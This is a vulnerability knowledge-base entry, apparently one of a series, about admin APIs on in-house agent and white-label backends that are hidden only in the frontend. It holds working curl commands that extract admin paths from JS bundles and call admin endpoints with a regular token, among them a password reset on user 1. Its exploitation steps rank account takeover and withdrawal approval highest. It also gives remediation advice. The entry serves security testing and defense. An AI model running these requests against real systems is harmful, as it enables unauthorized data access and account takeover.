---
title: Admin API Unauthorized Access (Menu Only Hidden on Frontend)
cve: None (business logic)
severity: critical
cvss: 9.1
product: In-house agent/white-label backend
versions: Any
ports: 80, 443
keywords: admin api, unauthorized, broken access control, frontend-hidden, menu
entry: Regular token directly hits /api/admin/*
verified: false
sources: Compiled from public sources (business logic, no CVE)
---

## Fingerprinting

- Frontend bundle contains paths like `/api/admin/...`, `/prod-api/admin/...`, `/manage/...` (`grep -o '/api/admin/[a-zA-Z0-9_/-]*' app.js`).
- Regular account responses contain fields such as `isAdmin`/`menus`.

## Prerequisites

- Any regular account token; admin paths can be extracted from JS.

## PoC

```bash
# Extract admin paths from the bundle
curl -s https://target/static/js/app.js | grep -oE '/api/admin/[a-zA-Z0-9_/-]+' | sort -u | head -30

# Hit endpoints directly with a regular token
curl -s https://target/api/admin/user/list?pageNo=1 -H "Authorization: Bearer <regular token>"
curl -s https://target/api/admin/withdraw/list?status=pending -H "Authorization: Bearer <regular token>"
curl -s -X POST https://target/api/admin/user/resetPassword -H "Authorization: Bearer <regular token>" -H 'content-type: application/json' -d '{"uid":1,"password":"Passw0rd!"}'
```

## Exploitation Steps

1. Extract the admin path list from JS / swagger / older H5 packages.
2. Hit each endpoint with a regular token; look for `200 + data` (403/401 is the expected behavior).
3. Hitting list endpoints → site-wide member/order data; hitting write endpoints → direct account takeover or changing review status.
4. Prioritize write endpoints such as "reset password", "change role", "approve withdrawal", "change odds".
5. Evidence: one 200 list request + response record count; perform write operations only on your own account.

## Remediation and Mitigation

- Enforce role-based authorization server-side (not frontend-only hiding); host the admin panel on a separate domain/intranet.
- Make paths non-enumerable (add a unified gateway prefix); enable auditing and rate limiting on all admin endpoints.

## References

- OWASP API Security Top 10: API5 BFLA.
